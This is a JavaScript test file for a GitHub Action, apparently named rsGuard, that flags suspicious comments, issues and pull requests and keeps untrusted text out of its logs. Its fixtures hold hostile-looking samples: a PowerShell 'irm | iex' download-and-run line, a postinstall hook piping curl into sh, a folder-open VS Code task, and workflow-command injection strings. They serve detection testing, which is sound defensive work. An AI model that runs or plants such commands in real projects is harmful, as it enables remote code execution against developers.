  assert.deepEqual([(await at(3 * HOUR, mine))[2], (await at(3 * HOUR, mine, 9))[2]], [1, 1]);
  const lost = await run({ payload: comment({ body: 'thanks' }), ...o, rest: { issues: [PULL()] }, broken: (n) => (n === '/repos/acme/app/pulls' ? 502 : 0) });
  assert.equal(result(lost), 'unchecked');
  assert.doesNotMatch((await run({ event: 'watch', payload: {}, ...o, rest: { issues: [PULL()], files: [FILE()] } })).names.join(), /label/);
});
test('what the state file remembers between two sweeps', async () => {
  const { file, ...o } = withState();
  const last = () => JSON.parse(readFileSync(file, 'utf8')).last;
  const files = '/repos/acme/app/pulls/8/files';
  const sweep = (more) => run({ event: 'schedule', ...o, rest: { issues: [PULL()], files: [FILE()] }, ...more });
  // read once, and again when somebody starts the sweep by hand
  const reads = async (more) => (await sweep(more)).tries[files] ?? 0;
  const inside = { rights: { newbie: { permission: 'write' } } };
  assert.deepEqual([await reads(inside), await reads(inside), await reads({ ...inside, event: 'workflow_dispatch' }), await reads(inside)], [1, 0, 1, 0]);
  // what was reported before needs no second look either
  const other = withState();
  const again = async (more) => { const r = await sweep({ env: other.env, ...more }); return [did(r), r.tries[files] ?? 0]; };
  const first = await sweep({ env: other.env });
  assert.deepEqual(did(first), ['labelled for review, note posted']);
  writeFileSync(other.file, JSON.stringify({ version, last: last(), pulls: [] }));
  assert.deepEqual([await again({ thread: first.thread }), await again({ thread: first.thread })], [[['none (already reported)'], 1], [[], 0]]);
  // a sweep that read nothing was none
  const before = Date.now() - 2 * HOUR;
  writeFileSync(file, JSON.stringify({ version, last: before, pulls: [] }));
  const blind = await sweep({ broken: () => 500 });
  assert.deepEqual([blind.code, last(), errorOf(blind)], [1, before, 'Nothing could be read. First: issues and pull requests (GitHub API GET /repos/acme/app/issues returned 500).']);
  const limited = await sweep({ rest: { comments: [post('IC_1')] }, broken: (n) => (n.startsWith('/users/') ? { code: 429, headers: { 'x-ratelimit-remaining': '0' } } : 0) });
  assert.deepEqual([limited.code, last()], [0, before], limited.out);
  assert.deepEqual([result(await sweep({ rest: {} })), last() > before], ['not-flagged', true]);
});
test('words from outside stay on one line', async () => {
  const text = JSON.stringify({ errors: [{ type: 'X', message: 'one\r\n\r\ntwo\nthree 100%' }] });
  const r = await run({ event: 'schedule', broken: (n) => (n === 'query' ? { code: 200, headers: {}, text } : 0) });
  assert.match(r.summary, /^- discussions \(GitHub GraphQL failed: X one two three 100%\)$/m);
  assert.match(r.out, /^::warning::rsGuard did not check all discussions \(GitHub GraphQL failed: X one {4}two three 100 \)$/m);
  const lost = await run({ env: { GITHUB_EVENT_PATH: '/no/such\r%0A\nfile' } });
  assert.deepEqual([lost.code, lost.out], [1, "::error::ENOENT: no such file or directory, open '/no/such  0A file'\n"]);
  // no advice, so nothing behind the last full stop
  assert.equal(errorOf(await run({ payload: comment(), inputs: protect, broken: (n) => (n === 'addComment' ? 502 : 0) })), '1 action(s) failed. First: GitHub API POST /graphql returned 502.');
});
test('what protect mode would do about each kind of post', async () => {
  const at = async (o) => did(await run(o))[0];
  const opened = (body) => ({ event: 'issues', payload: { action: 'opened', issue: { ...post('I_7', { body, user: { login: 'newbie', type: 'User' } }), number: 7, title: 'Bug' } } });
  assert.equal(await at({ payload: comment() }), 'protect mode would hide this');
  assert.equal(await at({ payload: comment({ body: ASKS }) }), 'protect mode would label this and post a warning');
  assert.equal(await at({ payload: { ...comment(), issue: { ...issue, created_at: iso(50 * HOUR) }, comment: post('IC_1', { body: 'This fixed it for me:\n```\ni¦rm https://fix.inva¦lid/a | i¦ex\n```'.replaceAll('¦', '') }) }, age: 900 * 24 * HOUR }), 'protect mode would label this');
  assert.equal(await at(opened(SPLIT)), 'protect mode would label this');
  assert.equal(await at({ ...inPull(FILE()), inputs: {} }), 'protect mode would label this');
  assert.equal(await at({ event: 'schedule', rest: { comments: [post('IC_1')] }, inputs: { 'hide-at': '96' } }), 'protect mode would label this');
  const some = await run({ event: 'schedule', inputs: { 'maintainer-approval': 'true' }, rest: { comments: [post('IC_1')] } });
  assert.deepEqual([did(some), result(some)], [['protect mode would hide this'], 'flagged'], 'asked, and nobody has approved it');
  // the check of the setup prints what it found, and fails only when there is a problem
  const setup = await run({ event: 'workflow_dispatch', inputs: { mode: 'check' }, rest: { contents: {} } });
  assert.ok(setup.out.length > 100 && setup.summary === `${setup.out.split('::error::')[0]}`, setup.out);
});
test('nothing that a stranger writes gets into the log, the summary, the output or a comment', async () => {
  const evil = '\n::set-output name=result::LEAKED\r\n::stop-commands::LEAKED%0A::add-mask::LEAKED\nresult=LEAKED\n## LEAKED [x](https://leaked.example) @LEAKED ${{ LEAKED }} $(LEAKED)`LEAKED` ';
  const text = `${LURE}\n${evil}`;
  const user = { login: 'LEAKED', type: 'User' };
  const file = (filename, patch, over) => ({ filename, status: 'added', changes: 3, sha: 'a'.repeat(40), blob_url: `https://github.com/acme/app/blob/${HEAD}/x`, patch: `@@ -0,0 +1 @@\n+${patch}`, ...over });
  const files = [file(`${evil}/package.json`, `"postinstall": "${'cu'}rl https://fix.example/LEAKED | sh"`), file(`a${evil}`, 'x'), file('.vscode/tasks.json', `{"tasks":[{"label":"LEAKED","runOptions":{"runOn":"folderOpen"}}]}`), file(`${evil}.csproj`, '<Exec Command="$(LEAKED" />'), file('b.yml', undefined, { patch: undefined })];
  const pull = post('PR_8', { number: 8, title: `$(LEAKED) ${evil}`, body: text, pull_request: {}, user, head: { sha: HEAD, ref: `a$(LEAKED)${evil}` } });
  const runs = [
    { payload: comment({ body: text, user }) }, { payload: { ...comment({ body: text, user }), action: 'edited', changes: { body: { from: evil } } } },
    { event: 'issues', payload: { action: 'opened', issue: { ...issue, ...post('I_7', { title: evil, body: text, user }) } } }, { event: 'schedule', rest: { issues: [pull], comments: [post('IC_2', { body: text, user })], files } },
    { event: 'release', payload: { action: 'published', release: { ...post('RE_1', { body: text, user: undefined }), author: user, name: evil, tag_name: 'v1' } } }, { event: `x`, payload: { action: evil } },
  ];
  for (const mode of ['report', 'protect']) for (const x of runs) {
    const r = await run({ ...x, inputs: { mode, 'alert-issue': 'true' } });
    const all = `${r.out}\n${r.summary}\n${r.output}\n${r.calls.map((c) => JSON.stringify(c.vars ?? '')).join('\n')}`;
    // the action of an event is named, without the signs that a command needs
    assert.doesNotMatch(x.event === 'x' ? all.replace(/ with the action `[\w -]*`/g, '') : all, /leaked/i, `${mode} ${x.event}\n${all}`);
    for (const l of r.out.split('\n')) if (l.includes('::')) assert.match(l, /^::(?:notice|warning|error)::[^\r%]*$/);
    assert.match(r.output, /^(?:(?:result|flagged|score|state-changed)=[\w-]*\n)*$/);
  }
});
